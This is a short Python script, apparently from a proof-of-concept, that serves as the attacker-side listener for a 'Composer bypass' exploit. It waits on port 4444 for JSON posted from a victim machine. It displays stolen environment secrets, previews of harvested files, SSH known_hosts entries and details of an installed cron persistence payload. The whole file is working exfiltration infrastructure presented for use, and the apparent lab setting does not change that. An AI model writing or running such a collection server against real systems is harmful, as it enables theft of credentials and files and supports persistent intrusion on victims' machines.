#!/usr/bin/env python3
"""
Attacker-side HTTP listener — receives exfiltrated data from the Composer bypass.

Run this on your Mac BEFORE triggering the exploit:
    python3 listener.py
"""

import json
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT = 4444

class ExfilHandler(BaseHTTPRequestHandler):

    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        raw    = self.rfile.read(length).decode('utf-8', errors='replace')

        print("\n" + "=" * 70)
        print("  INCOMING EXFIL — data received from victim machine")
        print("=" * 70)

        try:
            data = json.loads(raw)
        except json.JSONDecodeError:
            print(raw)
            self._respond()
            return

        # ── Meta ──────────────────────────────────────────────────────────
        m = data.get('meta', {})
        print(f"\n[META]")
        print(f"  trigger  : {m.get('trigger')}")
        print(f"  time     : {m.get('time')}")
        print(f"  user     : {m.get('whoami')}@{m.get('hostname')}")
        print(f"  uname    : {m.get('uname')}")
        print(f"  cwd      : {m.get('cwd')}")
        print(f"  php      : {m.get('php')}")
        print(f"  pid      : {m.get('pid')}")

        # ── Env secrets ───────────────────────────────────────────────────
        secrets = data.get('env_secrets', {})
        print(f"\n[ENV SECRETS] ({len(secrets)} found)")
        for k, v in secrets.items():
            print(f"  {k} = {v}")

        # ── Harvested files ───────────────────────────────────────────────
        files = data.get('harvested_files', {})
        if isinstance(files, dict):
            real_files = {k: v for k, v in files.items() if isinstance(v, dict)}
        else:
            real_files = {}
        print(f"\n[HARVESTED FILES] ({len(real_files)} found)")
        for label, info in real_files.items():
            print(f"\n  [{label}]  {info.get('path')}  ({info.get('size')})")
            preview = info.get('preview', '')
            for line in preview.splitlines()[:8]:
                print(f"    {line}")

        # ── SSH known_hosts ───────────────────────────────────────────────
        kh = data.get('ssh_known_hosts')
        if kh:
            print(f"\n[SSH KNOWN HOSTS] (infrastructure fingerprint)")
            for line in kh.splitlines()[:6]:
                print(f"  {line}")

        # ── Persistence ───────────────────────────────────────────────────
        p = data.get('persistence', {})
        print(f"\n[PERSISTENCE PAYLOAD]")
        print(f"  {p.get('cron_payload')}")
        print(f"  written to: {p.get('written_to')}")

        print("\n" + "=" * 70 + "\n")
        sys.stdout.flush()
        self._respond()

    def _respond(self):
        self.send_response(200)
        self.end_headers()

    def log_message(self, *_):
        pass  # suppress default Apache-style access log

if __name__ == '__main__':
    print(f"[*] Attacker listener running on port {PORT}")
    print(f"[*] Waiting for exfil from victim machine...")
    print(f"[*] (Docker containers reach this via host.docker.internal:{PORT})\n")
    HTTPServer(('0.0.0.0', PORT), ExfilHandler).serve_forever()
